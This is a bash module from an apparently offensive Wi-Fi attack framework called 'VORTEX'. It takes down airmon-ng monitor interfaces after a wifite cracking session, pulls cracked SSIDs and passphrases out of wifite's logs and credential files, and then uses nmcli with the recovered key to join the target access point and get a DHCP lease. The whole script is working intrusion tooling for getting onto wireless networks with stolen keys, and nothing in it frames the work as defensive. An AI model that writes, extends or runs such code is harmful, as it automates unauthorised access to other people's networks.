#!/bin/bash
# =============================================================================
#  VORTEX FRAMEWORK — Module 3: Interconnect & State Transition Engine
#  Stage 3: Monitor teardown, wifite log parsing, DHCP lease acquisition.
#  Exported globals: PARSED_SSID, PARSED_PASS, ASSIGNED_IP
# =============================================================================

PARSED_SSID=""
PARSED_PASS=""
ASSIGNED_IP=""

# -----------------------------------------------------------------------------
# teardown_monitor_mode
# Restores wireless interface to managed mode cleanly.
# Called after Wifite finishes AND on any interrupt/Ctrl+C.
# -----------------------------------------------------------------------------
teardown_monitor_mode() {
    echo ""
    echo -e "\e[33m[*] Restoring network stack and interface to managed mode...\e[0m"

    # Step 1: Stop the tracked monitor interface via airmon-ng
    if [ -n "${MONITOR_IFACE:-}" ]; then
        echo -e "\e[33m[*] Halting monitor interface: $MONITOR_IFACE\e[0m"
        airmon-ng stop "$MONITOR_IFACE" 2>/dev/null \
            && echo -e "\e[32m[+] airmon-ng released $MONITOR_IFACE\e[0m" \
            || echo -e "\e[33m[!] airmon-ng stop returned non-zero (attempting manual removal)\e[0m"
    fi

    # Step 2: Clean up any lingering monitor interfaces (e.g. wlan0mon, mon0)
    local all_mon
    all_mon=$(iw dev 2>/dev/null | awk '$1=="Interface" && $2~/mon/{print $2}')
    for mon_if in $all_mon; do
        echo -e "\e[33m[*] Removing lingering virtual interface: $mon_if\e[0m"
        ip link set "$mon_if" down   2>/dev/null
        airmon-ng stop "$mon_if"     2>/dev/null
        iw dev "$mon_if" del         2>/dev/null
        echo -e "\e[32m[+] Teardown complete for: $mon_if\e[0m"
    done

    # Step 3: Restore original interface to managed mode
    if [ -n "${ORIGINAL_IFACE:-}" ]; then
        echo -e "\e[33m[*] Setting $ORIGINAL_IFACE to managed mode...\e[0m"
        ip link set "$ORIGINAL_IFACE" down  2>/dev/null
        iw dev "$ORIGINAL_IFACE" set type managed 2>/dev/null
        ip link set "$ORIGINAL_IFACE" up    2>/dev/null
        echo -e "\e[32m[+] $ORIGINAL_IFACE set to managed mode.\e[0m"
    fi

    # Step 4: Restart NetworkManager service
    echo -e "\e[33m[*] Restarting NetworkManager daemon...\e[0m"
    nmcli radio wifi on 2>/dev/null
    if systemctl restart NetworkManager 2>/dev/null || service NetworkManager restart 2>/dev/null; then
        echo -e "\e[32m[+] NetworkManager restarted.\e[0m"
    else
        echo -e "\e[31m[-] Warning: NetworkManager restart failed. Run: sudo systemctl restart NetworkManager\e[0m"
    fi

    local delay="${NM_RESTART_DELAY:-3}"
    echo -e "\e[34m[*] Waiting ${delay}s for network stack to stabilize...\e[0m"
    sleep "$delay"

    # Step 5: Verify interface availability
    if [ -n "${ORIGINAL_IFACE:-}" ]; then
        if ip link show "${ORIGINAL_IFACE}" &>/dev/null; then
            echo -e "\e[32m[+] ✓ Interface $ORIGINAL_IFACE is back online in managed mode.\e[0m"
        else
            echo -e "\e[33m[!] Interface $ORIGINAL_IFACE not found. Attempting link up...\e[0m"
            ip link set "$ORIGINAL_IFACE" up 2>/dev/null
        fi
    fi
    echo ""
}

# -----------------------------------------------------------------------------
# parse_crack_logs <log_file>
# Extracts cracked SSID + password from wifite's cracked.txt or stream log.
# -----------------------------------------------------------------------------
parse_crack_logs() {
    local log_file="$1"

    echo -e "\e[34m[*] Stage 3.1 — Extracting cracked credentials from logs...\e[0m"

    local workspace
    workspace="$(dirname "$log_file")"
    local cracked_csv="${workspace}/cracked.txt"

    local csv_source=""
    if [ -f "${CRACKED_FILE:-}" ] && [ "$(wc -l < "$CRACKED_FILE")" -gt 1 ]; then
        csv_source="$CRACKED_FILE"
    elif [ -f "$cracked_csv" ] && [ "$(wc -l < "$cracked_csv")" -gt 1 ]; then
        csv_source="$cracked_csv"
    fi

    # Strategy 1: Parse cracked.txt CSV
    if [ -n "$csv_source" ]; then
        echo -e "\e[34m[*] Parsing wifite credential database: $csv_source\e[0m"
        # CSV header: Date,Target BSSID,Target ESSID,Encrypted?,Key
        PARSED_SSID=$(awk -F',' 'NR>1 && $5!="" {essid=$3; gsub(/^[[:space:]]+|[[:space:]]+$/, "", essid); print essid}' "$csv_source" | tail -n 1)
        PARSED_PASS=$(awk -F',' 'NR>1 && $5!="" {key=$5;  gsub(/^[[:space:]]+|[[:space:]]+$/, "", key);   print key}'   "$csv_source" | tail -n 1)
    fi

    # Strategy 2: Check cracked.json (newer wifite2 versions)
    local cracked_json="${workspace}/cracked.json"
    if [ -z "$PARSED_SSID" ] || [ -z "$PARSED_PASS" ]; then
        if [ -f "$cracked_json" ] && command -v python3 &>/dev/null; then
            local json_creds
            json_creds=$(python3 - "$cracked_json" <<'PYEOF'
import json, sys
try:
    with open(sys.argv[1]) as f:
        data = json.load(f)
    if isinstance(data, list):
        for entry in reversed(data):
            ssid = (entry.get("essid") or "").strip()
            psk = (entry.get("psk") or entry.get("key") or entry.get("pin") or "").strip()
            if ssid and psk:
                print(f"{ssid}\t{psk}")
                break
except Exception:
    pass
PYEOF
)
            if [ -n "$json_creds" ]; then
                PARSED_SSID="${json_creds%%$'\t'*}"
                PARSED_PASS="${json_creds#*$'\t'}"
            fi
        fi
    fi

    # Strategy 3: Fallback grep on stream log
    if [ -z "$PARSED_SSID" ] || [ -z "$PARSED_PASS" ]; then
        if [ -f "$log_file" ]; then
            echo -e "\e[33m[*] Checking session terminal log for cracked patterns...\e[0m"
            local clean_log
            clean_log=$(sed 's/\x1B\[[0-9;]*[mKHJ]//g' "$log_file")

            PARSED_SSID=$(echo "$clean_log" \
                | grep -i "cracked" \
                | grep -oP '(?<=\[)[^\]]+(?=\])' \
                | tail -n 1)

            PARSED_PASS=$(echo "$clean_log" \
                | grep -i "cracked" \
                | grep -oP '(?<=\()[^)]+(?=\))' \
                | tail -n 1)
        fi
    fi

    # Report results
    if [ -n "$PARSED_SSID" ] && [ -n "$PARSED_PASS" ]; then
        echo -e "\e[32m[+] Credentials successfully recovered:\e[0m"
        echo -e "    Target SSID : \e[36m$PARSED_SSID\e[0m"
        echo -e "    Passphrase  : \e[36m$PARSED_PASS\e[0m"
        return 0
    else
        echo -e "\e[33m[!] No cracked credentials found in log files.\e[0m"
        return 1
    fi
}

# -----------------------------------------------------------------------------
# authenticate_to_node <iface> <ssid> <psk>
# Connects the interface to the target AP via nmcli and acquires DHCP lease.
# -----------------------------------------------------------------------------
authenticate_to_node() {
    local iface="$1"
    local ssid="$2"
    local psk="$3"
    local timeout="${DHCP_TIMEOUT:-30}"
    local delay="${RESCAN_DELAY:-3}"

    if [ -z "$iface" ] || [ -z "$ssid" ]; then
        echo -e "\e[31m[-] authenticate_to_node: Missing interface or SSID.\e[0m"
        return 1
    fi

    echo -e "\e[34m[*] Connecting $iface to SSID: \e[36m$ssid\e[0m"

    # Ensure interface is up
    ip link set "$iface" up 2>/dev/null
    nmcli radio wifi on 2>/dev/null

    # Rescan wifi networks
    echo -e "\e[34m[*] Scanning for target AP broadcast (${delay}s)...\e[0m"
    nmcli dev wifi rescan ifname "$iface" &>/dev/null
    sleep "$delay"

    # Remove stale saved NetworkManager profile for this SSID if it exists
    if nmcli -t -f NAME connection show 2>/dev/null | grep -Fxq "$ssid"; then
        nmcli connection delete "$ssid" &>/dev/null || true
    fi

    # Connect to AP
    echo -e "\e[34m[*] Initiating WPA2 handshake authentication...\e[0m"
    local nmcli_out
    if [ -n "$psk" ] && [ "$psk" != "OPEN" ]; then
        nmcli_out=$(nmcli dev wifi connect "$ssid" password "$psk" ifname "$iface" 2>&1)
    else
        nmcli_out=$(nmcli dev wifi connect "$ssid" ifname "$iface" 2>&1)
    fi
    local nmcli_exit=$?

    if [ "$nmcli_exit" -ne 0 ]; then
        echo -e "\e[31m[-] nmcli connection failed (exit code: $nmcli_exit).\e[0m"
        echo -e "\e[33m[*] Diagnostic info: $nmcli_out\e[0m"
        return 1
    fi

    echo -e "\e[32m[+] Layer 2 link established to $ssid.\e[0m"

    # Poll for DHCP lease
    echo -e "\e[34m[*] Requesting DHCP lease from gateway (timeout: ${timeout}s)...\e[0m"
    local elapsed=0
    while [ "$elapsed" -lt "$timeout" ]; do
        ASSIGNED_IP=$(ip -4 addr show dev "$iface" 2>/dev/null \
            | awk '/inet /{print $2}' \
            | cut -d'/' -f1 \
            | head -n 1)

        if [ -n "$ASSIGNED_IP" ]; then
            echo -e "\e[32m[+] DHCP lease confirmed: \e[36m$ASSIGNED_IP\e[32m assigned to $iface\e[0m"
            return 0
        fi
        sleep 2
        elapsed=$((elapsed + 2))
        echo -ne "\r\e[33m[*] Polling for IP... (${elapsed}/${timeout}s)\e[0m"
    done

    echo ""
    echo -e "\e[31m[-] DHCP timeout after ${timeout}s. No IP assigned.\e[0m"
    return 1
}

# -----------------------------------------------------------------------------
# display_network_status <iface>
# Displays IP, Gateway, DNS, and Subnet info for the connected interface.
# -----------------------------------------------------------------------------
display_network_status() {
    local iface="$1"
    local ip_cidr
    ip_cidr=$(ip -4 addr show dev "$iface" 2>/dev/null | awk '/inet /{print $2}' | head -n 1)
    local gateway
    gateway=$(ip route show dev "$iface" 2>/dev/null | awk '/default/{print $3}' | head -n 1)
    local mac
    mac=$(ip link show dev "$iface" 2>/dev/null | awk '/link\/ether/{print $2}' | head -n 1)
    local dns
    dns=$(grep -E '^nameserver' /etc/resolv.conf 2>/dev/null | awk '{print $2}' | tr '\n' ' ')

    echo -e "\n\e[35m  ╔══════════════════════════════════════════════════════════════════════╗\e[0m"
    printf "\e[35m  ║  NETWORK CONFIGURATION : %-44s║\e[0m\n" "$iface"
    echo -e "\e[35m  ╚══════════════════════════════════════════════════════════════════════╝\e[0m"
    echo -e "    Interface   : \e[36m$iface\e[0m"
    echo -e "    MAC Address : \e[36m${mac:-unknown}\e[0m"
    echo -e "    IP Address  : \e[32m${ip_cidr:-none}\e[0m"
    echo -e "    Gateway     : \e[36m${gateway:-none}\e[0m"
    echo -e "    DNS Servers : \e[36m${dns:-default}\e[0m"
    echo -e "\e[35m  ──────────────────────────────────────────────────────────────────────\e[0m\n"
}
